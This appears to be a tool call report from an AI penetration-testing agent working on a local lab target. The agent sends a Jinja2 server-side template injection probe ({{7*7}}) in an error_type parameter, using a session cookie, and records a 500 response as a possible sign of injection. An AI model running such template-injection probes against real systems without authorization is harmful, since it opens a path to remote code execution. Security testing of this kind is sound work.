# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3
- **Identifier**: ssti_error_type_injection
- **Call ID**: 3KYlvU9uL5XGdHPJNb0qtM5VJLc

## Parameters

Parameter generation took **7.49s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "ssti_error_type_injection",
  "params": {
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvQKw.buP98hX9J75IrCmL-upbYnExHME",
    "https": "auto",
    "keyword": "49",
    "method": "GET",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10,
    "url": "http://127.0.0.1:32805/error?error_type={{7*7}}&error_message=test"
  },
  "call_expectations": "~3s, 200 with 49 indicates error_type rendered as Jinja2 template string; 500/traceback indicates template parse attempt; standard error page means negative"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvQKw.buP98hX9J75IrCmL-upbYnExHME'
https: auto
keyword: "49"
method: GET
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32805/error?error_type={{7*7}}&error_message=test
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32805/error?error_type={{7*7}}&error_message=test)
[info] request packet (284 bytes):
GET /error?error_type={{7*7}}&error_message=test HTTP/1.1
Host: 127.0.0.1:32805
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.asvQKw.buP98hX9J75IrCmL-upbYnExHME


[info] remote 127.0.0.1:32805 is open
[info] dns: 141ns, connect: 156.099µs, server: 16.658067ms, total: 17.395796ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:284] saved to /home/djx/yakit-projects/temp/http-request-3862818601.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-3562424488.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Tue, 08 Dec 2026 18:17:04 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
